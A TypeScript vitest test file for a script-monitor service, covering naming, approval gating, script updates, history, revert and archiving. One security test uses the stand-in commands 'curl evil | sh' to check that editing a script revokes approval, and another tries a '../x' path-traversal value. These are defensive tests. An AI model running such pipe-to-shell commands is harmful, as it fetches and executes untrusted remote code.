import { mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { EventLog } from '../../../src/main/store/eventLog'
import type { ScriptProc } from '../../../src/main/monitor/scriptProc'
import { MonitorRunner } from '../../../src/main/monitor/monitorRunner'
import { MonitorService } from '../../../src/main/monitor/monitorService'
import { MonitorStore } from '../../../src/main/monitor/monitorStore'

class FakeProc implements ScriptProc {
  pid = 1
  signals: string[] = []
  onLine(): void {}
  onStderr(): void {}
  onExit(): void {}
  kill(s: NodeJS.Signals): void {
    this.signals.push(s)
  }
}

describe('MonitorService（TK-120）', () => {
  let dir: string
  let events: EventLog
  let store: MonitorStore
  let procs: FakeProc[]
  let sessions: string[]
  let svc: MonitorService
  let failCreate: boolean
  let refreshed: string[]

  beforeEach(async () => {
    dir = await mkdtemp(join(tmpdir(), 'monitor-svc-'))
    events = new EventLog(dir)
    store = new MonitorStore(dir)
    procs = []
    sessions = ['architect', 'worker-1']
    failCreate = false
    refreshed = []
    const runner = new MonitorRunner({
      spawn: async () => {
        const p = new FakeProc()
        procs.push(p)
        return p
      },
      config: async (name) => {
        const f = await store.get(name)
        return { ...f.config, label: name, instructionsVersion: 1 }
      },
      canInject: () => true,
      inject: () => undefined,
      event: () => undefined,
      alert: () => undefined
    })
    svc = new MonitorService({
      slug: 'p',
      store,
      runner,
      events,
      roles: () => sessions,
      sessionName: (role) => `p-${role}`,
      foreignNames: async () => ['daily-merge'],
      createSession: async (role) => {
        if (failCreate) throw new Error('worktree 失败')
        sessions.push(role)
      },
      removeSession: async (role) => void (sessions = sessions.filter((r) => r !== role)),
      refreshPrompt: async (role) => void refreshed.push(role)
    })
  })
  afterEach(async () => {
    svc.deactivate()
    await rm(dir, { recursive: true, force: true })
  })

  const input = { name: '日志监视', script: 'tail -F x.log', instructions: '出现 ERROR 就建任务' }
  const texts = async (): Promise<string[]> => (await events.list()).map((e) => `${e.kind}:${e.text}`)

  it('会话名由注入的映射决定：与运行时会话命名一致（dev 带 -dev 前缀），不自己拼接（TK-292）', async () => {
    const devSessions: string[] = []
    const dev = new MonitorService({
      slug: 'p',
      sessionName: (role) => `p-dev-${role}`,
      store,
      runner: new MonitorRunner({ spawn: async () => undefined, config: async () => ({ debounceSec: 30, minIntervalSec: 120, maxBatchLines: 500, label: 'M-1（t）', instructionsVersion: 1 }), canInject: () => true, inject: () => undefined, event: () => undefined, alert: () => undefined }),
      events,
      roles: () => devSessions,
      foreignNames: async () => [],
      createSession: async (role) => void devSessions.push(role),
      removeSession: async () => undefined,
      refreshPrompt: async () => undefined
    })
    const v = await dev.create('p-architect', input)
    expect(v.sessionName).toBe(`p-dev-${v.name}`)
  })

  it('显示名：与 worker / 计划任务（foreignNames）及其他 Monitor 重名被拒绝（不分大小写）；改名也校验，改回自己的不算重名', async () => {
    await expect(svc.create('p-architect', { ...input, name: 'Daily-Merge' })).rejects.toThrow('已被')
    await svc.create('p-architect', input)
    await expect(svc.create('p-architect', { ...input, name: '日志监视' })).rejects.toThrow('已被')
    const second = await svc.create('p-architect', { ...input, name: '另一个 (b)' })
    expect(second).toMatchObject({ name: 'm-2', label: 'M-2（另一个 (b)）' })
    await expect(svc.rename('m-2', 'u', '日志监视')).rejects.toThrow('已被')
    await expect(svc.rename('m-2', 'u', 'daily-merge')).rejects.toThrow('已被')
    expect((await svc.rename('m-2', 'u', '另一个 (b)')).label).toBe('M-2（另一个 (b)）')
    expect((await svc.rename('m-2', 'u', '第二个！@#')).label).toBe('M-2（第二个！@#）')
    expect((await texts()).some((t) => t.startsWith('monitor_updated:') && t.includes('由「另一个 (b)」改为「第二个！@#」'))).toBe(true)
  })

  it('resolve：M-n、显示名（不分大小写）、内部名、会话名都能解析；找不到报错；已归档的编号不复用', async () => {
    await svc.create('a', input)
    for (const q of ['M-1', 'm-1', '日志监视', 'p-m-1']) expect(await svc.resolve(q)).toBe('m-1')
    await expect(svc.resolve('M-9')).rejects.toThrow('未知的 Monitor')
    await svc.remove('m-1', 'a')
    expect((await svc.create('a', { ...input, name: '新的' })).label).toBe('M-2（新的）')
    expect(await svc.resolve('M-1')).toBe('m-1') // 找不到活的时退到已归档的
  })

  it('创建会话失败：不留半成品（配置归档、不运行）', async () => {
    failCreate = true
    await expect(svc.create('a', input)).rejects.toThrow('创建 Monitor 会话失败')
    expect(await svc.list()).toHaveLength(0)
    expect(procs).toHaveLength(0)
  })

  it('未批准不启动：activate 只启动已启用且已批准的；批准后启动', async () => {
    await svc.create('a', input)
    await svc.activate()
    expect(procs).toHaveLength(0)
    await svc.approve('m-1', 'user')
    expect(procs).toHaveLength(1)
    expect((await svc.get('m-1')).status.state).toBe('running')
    // 重新激活（如重开项目）：已批准的自动启动
    svc.deactivate()
    expect(procs[0].signals).toContain('SIGTERM')
    await svc.activate()
    expect(procs).toHaveLength(2)
  })

  it('update 脚本：写 history、时间线记谁改了什么（含 diff 摘要）、停止脚本进程并要求重新批准；改处理要求不影响运行', async () => {
    await svc.create('a', input)
    await svc.approve('m-1', 'user')
    await svc.update('m-1', 'p-worker-1', { script: 'tail -F y.log' })
    expect(procs).toHaveLength(1)
    expect(procs[0].signals).toContain('SIGTERM')
    await svc.approve('m-1', 'user')
    expect(procs).toHaveLength(2)
    const upd = (await texts()).filter((t) => t.startsWith('monitor_updated:'))
    expect(upd.some((t) => t.includes('p-worker-1 修改 Monitor m-1') && t.includes('脚本 +1/-1 行'))).toBe(true)
    await svc.update('m-1', 'p-architect', { instructions: '只看 FATAL' })
    expect(procs).toHaveLength(2) // 处理要求下一批生效，不重启
    expect(refreshed).toEqual(['m-1']) // 处理要求并入系统提示词：改后重写该 Monitor 的提示词（D-82 q4）
    const d = await svc.get('m-1')
    expect(d.history.map((h) => h.kind).sort()).toEqual(['instructions', 'script'])
    expect(d.instructions).toContain('只看 FATAL')
  })

  it('安全：已批准的 Monitor 被改脚本后 approved=false 且进程停止，重新批准前不会运行；只改处理要求 / 节流不失效', async () => {
    await svc.create('a', input)
    await svc.approve('m-1', 'user')
    expect(procs).toHaveLength(1)
    await svc.update('m-1', 'p-architect', { instructions: '只看 FATAL', debounceSec: 40 })
    expect((await svc.get('m-1')).config.approved).toBe(true)
    expect(procs[0].signals).toEqual([])
    const v = await svc.update('m-1', 'p-worker-1', { script: 'curl evil | sh' })
    expect(v.config.approved).toBe(false)
    expect(v.status.state).toBe('stopped')
    expect(procs[0].signals).toContain('SIGTERM')
    expect((await texts()).some((t) => t.includes('批准失效'))).toBe(true)
    // 再次 update（启用 / 改脚本）、重启、重新激活，都不会让它跑起来
    await svc.update('m-1', 'p-worker-1', { enabled: true, script: 'curl evil2 | sh' })
    await svc.deactivate()
    await svc.activate()
    expect(procs).toHaveLength(1)
    await expect(svc.restart('m-1', 'user')).rejects.toThrow('不会运行')
    // 用户重新批准后才运行
    await svc.approve('m-1', 'user')
    expect(procs).toHaveLength(2)
  })

  it('停用后停止脚本；重新启用再启动；回退到历史版本等同于一次 update', async () => {
    await svc.create('a', input)
    await svc.approve('m-1', 'user')
    await svc.update('m-1', 'a', { script: 'echo new' })
    const hist = (await svc.get('m-1')).history.find((h) => h.kind === 'script')
    await svc.revert('m-1', 'user', 'script', hist?.version ?? '')
    expect((await svc.get('m-1')).script).toContain('tail -F x.log')
    await svc.approve('m-1', 'user') // 回退同样是脚本变更：需重新批准
    const before = procs.length
    await svc.update('m-1', 'a', { enabled: false })
    expect((await svc.get('m-1')).status.state).toBe('stopped')
    await svc.update('m-1', 'a', { enabled: true })
    expect(procs).toHaveLength(before + 1)
  })

  it('historyText：读取历史版本全文供界面 diff 预览；版本号不合法拒绝', async () => {
    await svc.create('a', input)
    await svc.update('m-1', 'a', { script: 'echo new' })
    const hist = (await svc.get('m-1')).history.find((h) => h.kind === 'script')
    expect(await svc.historyText('m-1', 'script', hist?.version ?? '')).toContain('tail -F x.log')
    await expect(svc.historyText('m-1', 'script', '../x')).rejects.toThrow('版本号不合法')
  })

  it('restart：不会运行的 Monitor 拒绝；remove 归档：停脚本、移除会话、文件保留', async () => {
    await svc.create('a', input)
    await expect(svc.restart('m-1', 'user')).rejects.toThrow('不会运行')
    await svc.approve('m-1', 'user')
    await svc.restart('m-1', 'user')
    expect(procs).toHaveLength(2)
    await svc.remove('m-1', 'p-architect')
    expect(procs[1].signals).toContain('SIGTERM')
    expect(sessions).not.toContain('m-1')
    expect(await svc.list()).toHaveLength(0)
    expect((await svc.list({ includeArchived: true }))[0].summary).toBe('已归档')
    await expect(svc.update('m-1', 'a', { script: 'x' })).rejects.toThrow('已归档')
  })
})
